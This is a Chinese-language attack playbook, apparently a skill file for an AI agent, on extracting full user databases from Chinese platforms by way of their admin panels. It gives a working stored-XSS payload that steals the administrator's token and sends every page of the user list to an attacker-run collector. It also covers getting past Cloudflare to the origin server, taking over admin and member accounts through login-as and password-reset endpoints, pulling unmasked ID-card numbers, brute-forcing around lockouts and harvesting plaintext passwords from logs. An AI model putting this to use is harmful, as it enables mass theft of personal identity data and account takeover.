---
name: admin-token-gated-dataset-extraction
aliases: ["后台接口才能拉全量数据", "用管理员token导全库", "分页接口一页页拉全量", "全量数据只能走后台api", "拿token把数据全拉走"]
description: "Use when the admin API is the only full-dataset source."
version: 1.0.0
tags: [admin-api, stored-xss, review-queue, dataset, cn-platform, collector, mass-assignment]
---

# 管理员 token 门后的全量数据集

适用：会员侧接口全部 self-scope（`pid`/`uid`/`mobile` 传参被忽略或报越权），全量用户表只出在管理 API（`/api/account/list` 一类），管理登录口令大字典 0 命中，管理 API 鉴权是 64hex 随机 token（非 JWT、无伪造面）。

目标：把「等口令」换成「让管理员的浏览器替我们拉库」。

## 0. 先证明几何，再决定投递

- 会员侧类型混淆/IDOR 一轮打空（数组/对象/字符串/float/负数 pid 全 `err_param` 或「超出查看限制」）后，再承认「管理 API 是唯一出口」。
- 管理 API 三态量测：无票 401、假 token 401；真实 token 是 64hex 随机 → 记「token 门」，立刻停止 JWT 伪造/密钥爆破的预算。
- 用户名 oracle 只用来确认账号存在（`status 8`=存在、`无法获取记录信息`=不存在），不改变口令结论。

## 1. 管理面板生产域名：先被动，后爆破

- **Shodan InternetDB 免费无 key**：`curl -s https://internetdb.shodan.io/<IP>` 的 `hostnames` 字段经常直接给出后台生产域（CT 日志挖不到的域名这里能命中）。同时给出它看到的端口/CPE，用来对照自己的全端口扫描。
- 拿到域后解析：后台域多在 CF 后面。**源站 IP 的默认 vhost 往往就是后台 SPA**——用 `curl -k https://<IP>/`（不带 Host）对照 `-H 'Host: <后台域>'` 的响应，两者若同一份 `<title>`/同长度，说明面板可从源站直连。
- 资产表里每个域（文件域、邀请域、APK 域、客服域）都过一遍 CT + 小子典；同一运营商常把新域指回同一台源站。crt.sh 会超时/回非 JSON，失败就换 InternetDB/被动 DNS，别在一棵树上吊死。

## 2. 源站 vhost 矩阵（CF 前置 ≠ 打不进）

- 对源站 443 用一批 Host 发同一请求，按 `<title>`/长度分组：**具名 vhost 可能只放 CF 段（非 CF IP 直连超时），但默认 vhost 常把同一份管理 SPA 发给任意 Host**。
- 直连源站绕过 CF/WAF，但**不绕过 token 门**——结论写「入口可达、鉴权未过」，不写成「已绕过」。
- 顺手确认默认 vhost 是否反代 `/api`（`POST /api/captcha` 回验证码 JSON = 反代成立）。

## 3. 审核队列是唯一读路径：先验证队列可达，再投载荷

- 从管理端 bundle 抽 `audit|review|pending|check` 路由，每个都是「会员可写、管理员必看」的实体；按「管理员每天必看」排序：**提现/充值审核 > KYC > 风采 > 反馈**。
- **队列可达性用错误阶梯先探，别先做载荷**：
  - 提现：`coin` 传资产码逐个试，回 `提现维护中` / `资金统筹期` / `单笔最小100` / `系统繁忙`——只有走到「最小额/业务校验」的通道才是开的。全站 `资金统筹期` = 平台已停出金，提现审核队列投不进。
  - 充值：`deposit2/create` 回 `无可用支付方式` = 通道全关。
  - 二密：`account/update{second_password}` 常可无旧密直接设置（平台差异，先试一次再设计流程）。
- 队列条目必须停在 pending 值（如 `status:3`）。**改状态前先做 mass-assignment 探测**：create/update 按枚举校验 `status`，合法值才推进；改成终态（如 `4`）后常回 `当前状态不可编辑`，不可回退——**不要批量把待审条目改离 pending**，要发就新发一批 pending。

## 4. 信标：必须国内可达

- 管理员的浏览器在 CN：境外 webhook 服务常不可达，**0 回连不等于「管理员没开审核页」**。
- 自建：`sslip.io` 域名 + Let's Encrypt 证书 + nginx 反代本地 collector（记录 method/path/headers/body），部署后用 curl 自测一条确认落盘，再投载荷。
- 纯 token 外带可用 DNS 分片（`dnslog.cn` 取域 + base64 切片 ≤40 字符/标签）；**拉库必须走 HTTPS POST**，DNS 只做兜底。

## 5. 载荷：要拉库，不要只偷 token

- 管理面板 token 常在 localStorage（从 bundle 里搜 `localStorage` 前缀确认 key，如 `movie_cra_token`）。载荷**同源 fetch 管理列表接口**（大 page_size 分页），每页 POST 到信标——一次触发 = 全库：

```html
<img src=x onerror="(async()=>{try{let t=localStorage['<token_key>'];for(let p=1;p<=60;p++){let r=await fetch('/api/<list>',{method:'POST',headers:{'Content-Type':'application/json','Authorization':'Bearer '+t},body:JSON.stringify({page:p,page_size:5000})});let d=await r.text();if(d&&d.length>50){await fetch('https://<collector>/ul?p='+p,{method:'POST',body:d});}}}catch(e){}})()">
```

- 覆盖多种渲染上下文：`<img onerror>`、`<svg onload>`、属性注入（`x" onerror="...`）、`javascript:`（`<a href>` 渲染时）。
- 自由文本字段先量列宽（`'A'*100/150/200` 试）：富文本字段常 >500，普通 varchar 约 245；超长回「请求失败/Data too long」就缩短，别把超长当「被过滤」。
- 提交后回读记录确认载荷原样入库（status 字段确认仍在待审值），再算「已布防」。

## 5.5 拿到的不是超管时：先走管理面内部的越权阶梯

很多平台只要拿到**任意一个低权管理员**（员工/客服/财务）token 就够了——先试内部阶梯，比继续攒字典快一个数量级：

1. **`login-as` 是免费超管。** `POST /api/admin/admins/{id}/login-as`（界面文案常是「以管理员身份登录」）**不需要目标账号的密码**，直接换出一个新会话；目标 id 通常是 `1`。先查操作日志导出（`operation_logs`）里有没有这条路径的历史调用——出现过就说明功能在用、参数格式也能从日志里的调用者/结果码反推。
2. **角色权限组合直接给完整数据面。** 常见中层角色同时带 `verify_logs.view` + `user_addresses.view` + `users.view`——这就是全量 KYC + 提现地址，不需要超管。`admins.create` 可建 role 1、`admins.edit` 可重置任意管理员密码、`admins.unlock` 可解掉被锁账号。
3. **先在自建/测试副本上把整条链跑通**（建超管 → 登入 → 回读一条数据）再上生产：生产上创建超管会留管理员记录与操作日志，测试副本能验证成功率和返回格式，不污染真实案卷。
4. 判据：`login-as` 回 200 且 body 带新 token = 成功；401/403 = 该角色无此权限（不是不存在）——换一个员工号或改用 `admins.edit` 重置口令。

## 5.6 会员侧：`login-as` + 改密，比追手机号更值钱

管理面拿到 users 编辑权时，有两条不需要任何会员口令的入口，产出的是**未脱敏**字段：

1. **`POST /api/admin/users/{id}/login-as`** → `{token, client_url}`。token 是会员会话，在**同实例**上打 `/api/auth/userinfo` 拿该用户完整档案。实测：`phone` 仍是 `155****4455`，但 `name` 与 `id_card`（18 位）**全明文**，另带 `invite_code` / `parent_id` / `parent2_id` / `parent3_id` / `register_invite_code`——一条就能把用户接回团队树。**脱敏是逐字段的，别因为手机号打码就判定整份档案不可用。** `client_url` 通常指向**另一个平台**的会员前端（不是当前站）——它是新资产的起点，立刻测绘兄弟盘并打它的管理面。兄弟盘与主站共用运营/技术班底，但**弱口令是分实例的**：同一批候选在主站 8 个账号全 400，兄弟盘 `admin/admin123` 一发就进；主站失败不能推出兄弟盘失败，反之亦然。
   - 方法可能是 GET 而不是 POST（POST 回 405 并列出 `Supported methods: GET, HEAD`）——按 405 的提示切方法，不要因为 POST 405 就判端点不存在。
2. **`PUT /api/admin/users/{id}/reset-password`**，body `{"login_password":"<新密码>"}` → 任意会员口令重置。字段名靠错误阶梯试：写 `password` 回「请至少填写一个密码」，换 `login_password` 直接 200。改完用「手机号 + 新密码」走会员端登录，**绕开账号级失败计数锁**。

两条都不需要手机号全码，所以**不要枚举掩码中间 4 位**：成本 10^4/人、2 发/秒下要 80 分钟一人，而且每次命中都会消耗该账号的 5 次登录锁预算，命中即锁。手机号打码时，用 `id_card` 当人↔人、人↔KYC 表、人↔银行卡表的连接键。

流水聚合、原件批量拉取与分卷交付的做法见 `references/ledger-and-media-bulk-pull.md`。

## 5.7 备份死了就走导出任务：面板内置的数据集出口

`POST /api/admin/backups` 造出来的文件落盘即删（见 Pitfalls），但同一套权限体系里的**导出任务**是同步可取的：

1. `POST /api/admin/exports {"type":"users"}` → `{task_id}`。`type` 是服务端枚举，写错回 `422 选择的 type 无效`；合法值从菜单接口的 `permission_key` 反推（`users` / `operation_logs` / `login_logs` / `verify_logs` / `recharge_order` / `withdraw_order` …），逐个试到 200。
2. 轮询 `GET /api/admin/exports?per_page=50` 找该 id，等 `status=1` 且 `file_size>0`。
3. `GET /api/admin/exports/{id}/download` 直接回 xlsx（`Content-Type: application/vnd.openxmlformats-officedocument.spreadsheetml.sheet`）。**200 + JSON body = 文件不存在，不是成功**；判据是 content-type 和字节数。

**分页被夹紧、token 中途失效，两者都按实测值处理。** `per_page=100` 实测只回 50 就按 50 算页数；同一 token 拉到约 1000 行（~20 页）后开始回 `{"code":null,"message":"Unauthenticated."}`——这是**该重登**，不是数据到底了。做法：每 15 页主动重新登录换新 token，遇 `Unauthenticated` 就重登后重发同一页，只有业务错误码才停。整个「登录 → 拉完 N 张表」放在同一个脚本里跑完，别中途交回人工，否则每轮都要从第 1 页重来。

导出口径要单独实测：手机号常被脱敏成 `138****0099`，但 `id_card` 往往全明文——所以导出是「补全身份维度」的出口，不是手机号出口。

**导出只覆盖你所在的那套库。** 快照副本导出 49,264 行不等于生产 84,663 行；分母必须从生产侧（自增 uid 上限、订单数、公告号）另取，覆盖 % 单独写。

## 6. 交付口径

- 报「陷阱清单（条数/字段/变体/信标 URL）+ 唯一解锁条件（管理员打开审核页）」；**不把排队中的陷阱写成已得数据**。
- 全量分母用任何泄露 uid 的 max-min 或注册响应里的自增 id 推，覆盖 % 单独写。

## Pitfalls

- 把 CF 具名 vhost 的超时当「后台不可达」→ 默认 vhost 可能裸奔同一面板；先做 Host 矩阵再下结论。
- 把境外信标 0 回连当「管理员没审核」→ 国内不可达；换自建 HTTPS 信标。
- 批量把 pending 改成 published/approved → 终态锁编辑，队列里的陷阱全废；先探测枚举，再小批量。
- 在「资金统筹期」平台上做提现/充值审核队列陷阱 → 单据生成不了，白做；先跑通道阶梯。
- 只偷 token 不拉库 → 拿到 token 还要再找入口重放；一步到位的载荷直接拉列表回传。
- 用假 Luhn 卡号建收款卡时先确认字段名（`real_name/bank_name/open_bank/card_num`，不是 `account/account_bank`）——字段名错会一直卡在「字段不能为空」，与内容校验无关。
- **`更新成功` 是通用回执，不是字段生效证据。** `account/update` 对任意字段名（`pid`/`level`/`auth_status`/`user_id`/`recommend_code`）都回 `{"msg":"更新成功","status":0}`，但回读只有白名单列（`avatar`/`nickname`/`real_name`）真的变化。批量赋值判据统一为「提交 → 回读 → diff」，回读不变就不算命中；不要拿回执写 mass-assignment。
- **「备份完成」不等于「备份可取」。** 后台备份记录会显示 `status=1`、文件大小、表数，但文件常落在私育磁盘：`/storage/backups/<file>` 直接 404，`/api/admin/backups/{id}/download` 回「备份文件不存在或已被清理」，新建后立刻取也一样（cron 落盘即转对象存储）。别把备份当成拿口令哈希的路径；要哈希改走导出接口、SQLi 或服务层 RCE。
- **资料字段本身就是管理端渲染面。** 后台会员列表/详情页按 `<img src=值>` 渲染头像，把 `avatar` 换成属性注入串（`http://x/" onerror="..." x="`）并用 `account/info` 回读确认已入库，就多出一条「管理员打开列表即触发」的投递面，不需要任何新接口。
- **`29|8u6cvIsk...` 这种「数字|40位随机」不是 JWT，是 Laravel Sanctum personal access token。** 它在 `personal_access_tokens` 表里只存 sha256，没有离线伪造面，也不能跨实例复用（两个站各自独立签发，同一串在副本上有效、在源站上 401）。判定为 Sanctum 后立刻停 JWT 弱密钥 / alg 混淆的预算，改走口令、会话或数据面。
- **操作日志的 `params` 是明文凭据面，但脱敏是按字段名生效的。** `password` 被打成 6 位掩码，而 `password_confirmation` / `new_password` / `confirm_password` / `login_password` / `trade_password` 原样留明文。审计时按 `(password|passwd|pwd|pw)` 全量 grep，不要只看 `password` 一个键。
- **判断「这条改密记录是员工的还是我的」必须按 `admin_name` 过滤。** 自己跑过的改密/建号会写进同一张操作日志，`op=<自己账号>` 的记录是测试产物；不先排除自有账号，就会把自设口令当成员工的真实口令去撞生产，白烧一轮锁定预算。
- **同一个 token、同一个实例，IP 白名单是逐路由的。** 同一批请求里 `/api/admin/users` 回 403「IP 已被禁止」而 `/api/admin/admins` `/dashboard` `/sessions` `/payment-channels` 只回 401「请先登录」。所以「这个面板封了我的 IP」是错结论——先建路由矩阵，把「只校验 token」的那批挑出来，它们只要任一有效 token 就能进。
- **`CF-Connecting-IP` 伪造是死路。** Cloudflare 前置时会用它自己的值覆盖该头，其余 `X-Forwarded-For` / `X-Real-IP` / `True-Client-IP` 一律不参与白名单判定（换 9 个内网/回环 IP 全部 403）——不要在 XFF 上再花轮次，改换出口 IP 或换维度。
- **快照不等于近期副本，先定年再谈缺口。** 拿全量行数去和实时自增上限做差之前，先在快照上做注册时间月分布（注册时间的 min/max + 按月计数）：一份 49,264 行的副本若最晚注册停在 7 月底、8 月之后只剩测试号，那它是**7 月的快照**，与生产 84,663 的差额是 3.5 个月的自然增长，不是「刚新增 35,399 人」。把快照当近日副本会让缺口叙事整体错位，也会把「只差一点」写成结论。缺口的口径永远是「快照 max(注册时间) 之后的新增」，不是「实时总数 − 行数」。
- **先读 `google_2fa_enabled` 再决定给哪个账号投密码预算。** 管理列表逐账号带这个字段；开了 2FA 的账号即使口令命中也要 TOTP，口令爆破对它结构性无效——从候选里剔除，别把 5 发锁预算花在进不去的门上。
- **同一账号的三种响应语义要分开记账，出口轮换只对 IP 那一种有效。** `400 账号或密码错误` = 已过 IP 闸门、密码校验真的跑了（这一发才算测试）；`403 您的 IP 已被禁止访问` = IP 闸门拦下、密码校验没跑（换出口重发，不计失败次数）；`登录失败次数过多 / 账号已被临时锁定` = 账号维度，换多少出口都一样。把 403 记成「密码错」会让整轮结论作废。
- **拿到快照副本的超管后，先取证再改密。** 副本的 `admins` 表存的是生产在快照时刻的哈希；一旦用超管重置了某个账号的 `login_password`（或建同名测试号覆盖），那份哈希就永久没了，而生产口令往往正要从这里反推。顺序固定：先导出管理员列表（含 2FA / 角色 / 最后登录 IP）→ 再导出操作与登录日志 → 最后才动账号，且只动确认与取证目标无关的。
- **白名单的实际存放在 `ip-rules` 表，不在 `settings`。** 结构 `{id, type(1/2), ip(支持 CIDR), remark, is_enabled}`；`settings` 里带 whitelist 字样的项（`*_whitelist_user_ids` / `*_test_whitelist`）都是功能白名单（用户 ID 列表），与 IP 白名单无关，别在上面找豁免条件。
